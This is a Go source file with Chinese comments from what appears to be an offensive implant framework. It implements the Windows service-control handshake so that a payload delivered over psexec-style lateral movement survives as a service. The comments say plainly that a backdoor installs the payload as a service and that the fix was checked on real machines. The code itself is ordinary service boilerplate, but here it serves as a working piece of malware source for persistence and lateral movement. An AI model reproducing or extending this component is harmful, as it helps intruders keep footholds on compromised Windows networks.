package core

import (
	"syscall"
	"unsafe"

	"golang.org/x/sys/windows"
)

// Windows 服务形态启动支持（psexec 投递的叶子）。
//
// SCM 启动服务后要求进程在 30 秒内调用 StartServiceCtrlDispatcher 并上报
// SERVICE_RUNNING，否则 StartService 返回 1053
// 「The service did not respond to the start or control request in a timely
// fashion」并终止服务进程——实机验证时 psexec 正卡在这里：后门把载荷写成
// 服务，但载荷自己不做 SCM 握手，服务刚起就被 SCM 杀掉。
//
// 这里实现最小 SCM 握手：检测到服务上下文就注册控制处理器、立即上报
// RUNNING，然后在独立协程里跑主循环，主线程留在分发器里直到收到 STOP。

const (
	svcWin32OwnProcess   = 0x00000010
	svcStateStopped      = 0x00000001
	svcStateRunning      = 0x00000004
	svcAcceptStop        = 0x00000001
	svcAcceptShutdown    = 0x00000004
	svcControlStop       = 0x00000001
	svcControlShutdown   = 0x00000005
	svcStatusHandleInval = 0
)

// lateralServiceName 定义在 core/lateralexec.go（两棵 Windows 树逐字节一致，
// 常量放那边才能共享）；这里只说明它与分发器表的关系：
//
// StartServiceCtrlDispatcher 用它把「SCM 启动的这个进程」和分发器表里的
// 服务项对上：表里填 nil 或别的名字时，SCM 会判成 1063
// ERROR_FAILED_SERVICE_CONTROLLER_CONNECT（实机验证：进程在跑，StartService
// 仍回 1053）。投递侧必须用同一个常量建服务，两边保持一致。

// serviceStatus 对应 SERVICE_STATUS。
type serviceStatus struct {
	ServiceType             uint32
	CurrentState            uint32
	ControlsAccepted        uint32
	Win32ExitCode           uint32
	ServiceSpecificExitCode uint32
	CheckPoint              uint32
	WaitHint                uint32
}

// serviceTableEntry 对应 SERVICE_TABLE_ENTRYW。
type serviceTableEntry struct {
	ServiceName *uint16
	ServiceProc uintptr
}

var (
	advapiSvc                       = syscall.NewLazyDLL("advapi32.dll")
	procStartServiceCtrlDispatcherW = advapiSvc.NewProc("StartServiceCtrlDispatcherW")
	procRegisterServiceCtrlHandlerW = advapiSvc.NewProc("RegisterServiceCtrlHandlerW")
	procSetServiceStatus            = advapiSvc.NewProc("SetServiceStatus")

	// svcTable/svcStatusHandle 放包级变量：分发器调用是阻塞的，服务表在
	// C 侧存活期间必须一直有效，不能放在可能增长的栈上。
	svcTable        [2]serviceTableEntry
	svcStatusHandle uintptr
	svcStopCh       = make(chan struct{})
)

// reportServiceStatus 上报服务状态（句柄未就绪时静默跳过）。
func reportServiceStatus(state uint32) {
	if svcStatusHandle == svcStatusHandleInval {
		return
	}
	st := serviceStatus{ServiceType: svcWin32OwnProcess, CurrentState: state}
	if state == svcStateRunning {
		st.ControlsAccepted = svcAcceptStop | svcAcceptShutdown
	}
	_, _, _ = procSetServiceStatus.Call(svcStatusHandle, uintptr(unsafe.Pointer(&st)))
}

// serviceControlHandler 是 SERVICE_CONTROL_HANDLER 回调：收到 STOP/SHUTDOWN
// 时上报 STOPPED 并放行分发器。
func serviceControlHandler(ctrl uintptr) uintptr {
	switch ctrl {
	case svcControlStop, svcControlShutdown:
		reportServiceStatus(svcStateStopped)
		select {
		case <-svcStopCh:
		default:
			close(svcStopCh)
		}
	}
	return 0
}

// serviceMain 是 SERVICE_MAIN_FUNCTION 回调：注册控制处理器、上报 RUNNING、
// 起主循环协程，然后阻塞到停止。
func serviceMain(argc uintptr, argv uintptr) uintptr {
	name, _ := windows.UTF16PtrFromString(lateralServiceName)
	h, _, _ := procRegisterServiceCtrlHandlerW.Call(
		uintptr(unsafe.Pointer(name)), syscall.NewCallback(serviceControlHandler))
	svcStatusHandle = h
	reportServiceStatus(svcStateRunning)
	go MainLoop()
	<-svcStopCh
	return 0
}

// StartAsServiceIfNeeded 检测并接管服务上下文。
//
// 返回 true 表示当前进程由 SCM 启动且已按服务运行（调用方直接 return）；
// 返回 false 表示不是服务上下文（错误 1063），调用方走普通启动路径。
func StartAsServiceIfNeeded() bool {
	svcTable[0] = serviceTableEntry{
		ServiceName: windows.StringToUTF16Ptr(lateralServiceName),
		ServiceProc: syscall.NewCallback(serviceMain),
	}
	svcTable[1] = serviceTableEntry{}
	r1, _, _ := procStartServiceCtrlDispatcherW.Call(uintptr(unsafe.Pointer(&svcTable[0])))
	// 分发器只在服务停止后返回；返回 0 且错误 1063 表示不是服务上下文。
	return r1 != 0
}
